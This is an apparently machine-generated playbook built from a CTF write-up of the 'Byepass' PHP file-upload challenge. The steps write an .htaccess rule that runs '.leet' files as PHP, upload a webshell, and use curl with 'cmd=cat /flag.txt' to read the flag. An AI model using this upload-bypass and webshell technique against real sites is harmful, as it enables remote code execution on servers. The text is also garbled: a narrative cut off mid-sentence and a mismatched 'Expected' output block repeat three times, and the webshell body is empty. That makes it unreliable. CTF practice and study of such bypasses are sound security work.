# Byepass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9EAD4FB8EE2F91B1`
> Repository: siunam321/CTF-Writeups
> Original path: NahamCon-EU-CTF-2022/Web/Byepass/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/NahamCon-EU-CTF-2022/Web/Byepass/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** NahamCon EU CTF 2022
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆ Challenge difficulty: Medium

## Concept

Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆ Challenge difficulty: Medium

## Objective

Reproduce the documented solution for Byepass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- Find The Flag
- Find The Flag (command 2)
- Find The Flag (command 3)

## Tools

curl, file, dig

## Phases

### analysis: Background

Author: @JohnHammond#6971 Help yourself Say Goodbye to days gone by with our easy online service! Upload your photos to capture the memory, cherish them with friends and family, and savor the time we have together! Retrieve the flag out of the root of the filesystem /flag.txt. Press the Start button on the top-right to begin this challenge. Connect with: http://challenge.nahamcon.com:30983 Attachments:

**Expected:** ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass]
└─# file byepass.7z 
byepass.7z: 7-zip archive data, version 0.4

### flag_recovery: Find The Flag

Let's extract all the files in side 7zip: Home page: /save_memories.php: Looks like we can upload a file to the server! Let's dig deeper into the source code: Let's break it down! After upload a file, it checks: If it's empty, uploadOk set to 0 If the extension is in the blacklist, uploadOk set to 0 If the file size is greater than 500000, uploadOk set to 0 Then, if uploadOk is 1, do: Move the uploaded file to the destination, which is /var/www/html/uploads/ Armed with above information, we can

Documented artifact:
┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass]
└─# echo "AddType application/x-httpd-php .leet" > .htaccess

**Expected:** ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass]
└─# 7z e byepass.7z
[...]

┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass]
└─# ls -lah               
total 3.0M
drwxr-xr-x 6 root root 4.0K Dec 16 22:55 .
drwxr-xr-x 3 root root 4.0K Dec 16 22:54 ..
-rw-r--r-- 1 root root 535K Mar 23  2022 01.jpg
-rw-r--r-- 1 root root 247K Mar 23  2022 02.jpg
-rw-r--r-- 1 root root 523K Mar 23  2022 03.jpg
drwx------ 2 root root 4.0K Dec 10 15:47 assets
-rw-r--r-- 1 nam  nam  1.4M Dec 16 22:54 byepass.7z
drwx------ 2 root root 4.0K Mar 23  2022 css
-rw-r--r-- 1 root root  215 Dec 10 18:51 Dockerfile
drwx------ 2 root root 4.0K Mar 23  2022 img
-rw-r--r-- 1 root root 5.8K Dec 10 18:48 index.php
-rw-r--r-- 1 root root  70K Dec 10 17:28 php.ini
-rw-r--r-- 1 root root 5.2K Dec 10 18:02 save_memories.php
-rw-r--r-- 1 root root 206K Dec 10 16:06 styles.css
drwxr-xr-x 2 root root 4.0K Dec 10 16:14 www
...
<?php
error_reporting(E_ALL);
ini_set('display_errors',1);

$target_dir = "/var/www/html/uploads/";
$uploadOk = 1;

$ext_denylist = array(
    "php",
    "php2",
    "php3",
    "php4",
    "php5",
    "php6",
    "php7",
    "phps",
    "phps",
    "pht",
    "phtm",
    "phtml",

### flag_recovery: Find The Flag (command 2)

Let's extract all the files in side 7zip: Home page: /save_memories.php: Looks like we can upload a file to the server! Let's dig deeper into the source code: Let's break it down! After upload a file, it checks: If it's empty, uploadOk set to 0 If the extension is in the blacklist, uploadOk set to 0 If the file size is greater than 500000, uploadOk set to 0 Then, if uploadOk is 1, do: Move the uploaded file to the destination, which is /var/www/html/uploads/ Armed with above information, we can

Documented artifact:
┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass]
└─# echo '' > webshell.leet

**Expected:** ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass]
└─# 7z e byepass.7z
[...]

┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass]
└─# ls -lah               
total 3.0M
drwxr-xr-x 6 root root 4.0K Dec 16 22:55 .
drwxr-xr-x 3 root root 4.0K Dec 16 22:54 ..
-rw-r--r-- 1 root root 535K Mar 23  2022 01.jpg
-rw-r--r-- 1 root root 247K Mar 23  2022 02.jpg
-rw-r--r-- 1 root root 523K Mar 23  2022 03.jpg
drwx------ 2 root root 4.0K Dec 10 15:47 assets
-rw-r--r-- 1 nam  nam  1.4M Dec 16 22:54 byepass.7z
drwx------ 2 root root 4.0K Mar 23  2022 css
-rw-r--r-- 1 root root  215 Dec 10 18:51 Dockerfile
drwx------ 2 root root 4.0K Mar 23  2022 img
-rw-r--r-- 1 root root 5.8K Dec 10 18:48 index.php
-rw-r--r-- 1 root root  70K Dec 10 17:28 php.ini
-rw-r--r-- 1 root root 5.2K Dec 10 18:02 save_memories.php
-rw-r--r-- 1 root root 206K Dec 10 16:06 styles.css
drwxr-xr-x 2 root root 4.0K Dec 10 16:14 www
...
<?php
error_reporting(E_ALL);
ini_set('display_errors',1);

$target_dir = "/var/www/html/uploads/";
$uploadOk = 1;

$ext_denylist = array(
    "php",
    "php2",
    "php3",
    "php4",
    "php5",
    "php6",
    "php7",
    "phps",
    "phps",
    "pht",
    "phtm",
    "phtml",

### flag_recovery: Find The Flag (command 3)

Let's extract all the files in side 7zip: Home page: /save_memories.php: Looks like we can upload a file to the server! Let's dig deeper into the source code: Let's break it down! After upload a file, it checks: If it's empty, uploadOk set to 0 If the extension is in the blacklist, uploadOk set to 0 If the file size is greater than 500000, uploadOk set to 0 Then, if uploadOk is 1, do: Move the uploaded file to the destination, which is /var/www/html/uploads/ Armed with above information, we can

Documented artifact:
┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass]
└─# curl http://challenge.nahamcon.com:31150/webshell.leet --get --data-urlencode "cmd=cat /flag.txt"
<REDACTED_FLAG>

**Expected:** ┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass]
└─# 7z e byepass.7z
[...]

┌──(root🌸siunam)-[~/ctf/NahamCon-EU-CTF-2022/Web/Byepass]
└─# ls -lah               
total 3.0M
drwxr-xr-x 6 root root 4.0K Dec 16 22:55 .
drwxr-xr-x 3 root root 4.0K Dec 16 22:54 ..
-rw-r--r-- 1 root root 535K Mar 23  2022 01.jpg
-rw-r--r-- 1 root root 247K Mar 23  2022 02.jpg
-rw-r--r-- 1 root root 523K Mar 23  2022 03.jpg
drwx------ 2 root root 4.0K Dec 10 15:47 assets
-rw-r--r-- 1 nam  nam  1.4M Dec 16 22:54 byepass.7z
drwx------ 2 root root 4.0K Mar 23  2022 css
-rw-r--r-- 1 root root  215 Dec 10 18:51 Dockerfile
drwx------ 2 root root 4.0K Mar 23  2022 img
-rw-r--r-- 1 root root 5.8K Dec 10 18:48 index.php
-rw-r--r-- 1 root root  70K Dec 10 17:28 php.ini
-rw-r--r-- 1 root root 5.2K Dec 10 18:02 save_memories.php
-rw-r--r-- 1 root root 206K Dec 10 16:06 styles.css
drwxr-xr-x 2 root root 4.0K Dec 10 16:14 www
...
<?php
error_reporting(E_ALL);
ini_set('display_errors',1);

$target_dir = "/var/www/html/uploads/";
$uploadOk = 1;

$ext_denylist = array(
    "php",
    "php2",
    "php3",
    "php4",
    "php5",
    "php6",
    "php7",
    "phps",
    "phps",
    "pht",
    "phtm",
    "phtml",

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `NahamCon-EU-CTF-2022/Web/Byepass/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/NahamCon-EU-CTF-2022/Web/Byepass/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
